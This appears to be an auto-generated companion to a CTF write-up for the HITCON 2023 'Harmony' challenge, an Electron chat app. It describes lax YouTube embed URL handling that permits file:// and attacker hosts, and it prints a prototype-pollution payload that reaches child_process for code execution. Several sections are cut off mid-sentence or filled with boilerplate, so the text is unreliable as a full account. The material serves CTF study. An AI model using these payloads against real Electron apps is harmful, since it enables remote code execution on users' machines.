# Harmony

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D27DF35874451410`
> Repository: maple3142/My-CTF-Challenges
> Original path: HITCON CTF 2023/Harmony/README.md
> Source: https://github.com/maple3142/My-CTF-Challenges/blob/7b3e786a2c20812f4da23536c7817bdfe8113dd6/HITCON%20CTF%202023/Harmony/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** HITCON CTF 2023
**Difficulty:** 

## Description

Harmony is the sleek and minimalist chat application poised to replace Discord, offering users a clutter-free and straightforward platform for seamless communication and collaboration.

## Concept

Harmony is the sleek and minimalist chat application poised to replace Discord, offering users a clutter-free and straightforward platform for seamless communication and collaboration.

## Objective

Reproduce the documented solution for Harmony and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- YouTube embed link processing
- RCE using Client-side prototype pollution
- RCE using Client-side prototype pollution (command 2)
- Unintended - RCE using `webview` preload

## Tools

file, docker

## Phases

### analysis: YouTube embed link processing

In TextMessage.vue, the getYoutubeEmbedUrl function is used to process YouTube embed links. Apparently, a url like https://www.youtube.com.attacker.com/watch?v=abc will be converted into https://www.youtube.com.attacker.com/embed/abc, so this means we can embed any external website in the iframe. But there is actually more than that as it doesn't check nor overwrite the protocol part of the url, so we can try to play with file://. For example, file://www.youtube.com.attacker.com/watch?v=../etc/p

Documented artifact:
function getYoutubeEmbedUrl(url: string): string | null {
	// known youtube url formats
	// https://www.youtube.com/watch?v=hI34Bhf5SaY
	// https://youtu.be/w4U9S5eX3eY
	// https://m.youtube.com/watch?v=kv4UD4ICd_0
	// https://music.youtube.com/watch?v=GL5s27qtvWw
	// https://www.youtube.com/v/ZK64DWBQNXw
	// https://m.youtube.com/v/dQw4w9WgXcQ
	// https://www.youtube.com/e/F5GjEwI8wEA
	// https://m.youtube.com/e/4daUOEfnYKI
	const parsed = new URL(url)
	if (parsed.hostname === 'youtu.be') {
		parsed.hostname = 'www.youtube.com'
		parsed.pathname = `/embed${parsed.pathname}`
		return parsed.href
	}
	const ythost = /\w+\.youtube\.com/
	if (!ythost.test(parsed.hostname)) {
		return null
	}
	parsed.hostname = parsed.hostname.replace(ythost, 'www.youtube.com')
	if (parsed.pathname === '/watch') {
		parsed.pathname = `/embed/${parsed.searchParams.get('v')}`
		parsed.search = ''
		return parsed.href
	}
	if (parsed.pathname.startsWith('/v/') || parsed.pathname.startsWit

### exploitation: RCE using Client-side prototype pollution

Now, you can execute arbitrary JavaScript in a window with contextIsolation and sandbox disabled, can you escape? There was a research called ElectroVolt, which shows various ways to exploit an Electron application. In page 25, it shows that you can use *prototype pollution* to leak Electron's internal modules. Why does this happens? It is because contextIsolation refers to whether preload script (and Electron's internal) is isolated from the code running on the website. When contextIsolation is

```javascript
function __webpack_require__(r) {
	var n = t[r];
	if (void 0 !== n)
		return n.exports;
	var i = t[r] = {
		exports: {}
	};
	return e[r](i, i.exports, __webpack_require__),
	i.exports
}
```

**Expected:** shows various ways to exploit an Electron application.

### exploitation: RCE using Client-side prototype pollution (command 2)

Now, you can execute arbitrary JavaScript in a window with contextIsolation and sandbox disabled, can you escape? There was a research called ElectroVolt, which shows various ways to exploit an Electron application. In page 25, it shows that you can use *prototype pollution* to leak Electron's internal modules. Why does this happens? It is because contextIsolation refers to whether preload script (and Electron's internal) is isolated from the code running on the website. When contextIsolation is

```javascript
Object.defineProperty(Object.prototype, './lib/renderer/api/ipc-renderer.ts', {
    set(v) {
        console.log('set', v)
        this.module.exports._load('child_process').execSync('id')
    }
})
```

**Expected:** shows various ways to exploit an Electron application.

### exploitation: Unintended - RCE using `webview` preload

@drbrix from justCatTheFish solved this challenge in a mostly same way, except for the last step When using prototype pollution, he pollutes Object.prototype.sandbox to false and Object.prototype.webview to true. This means the new prompt window will webview tag available, so you can get an easy RCE by: Then in whatever.js, you can require anything you want.

Documented artifact:

## Source

- Repository: `maple3142/My-CTF-Challenges`
- Path: `HITCON CTF 2023/Harmony/README.md`
- Commit: `7b3e786a2c20812f4da23536c7817bdfe8113dd6`
- URL: https://github.com/maple3142/My-CTF-Challenges/blob/7b3e786a2c20812f4da23536c7817bdfe8113dd6/HITCON%20CTF%202023/Harmony/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
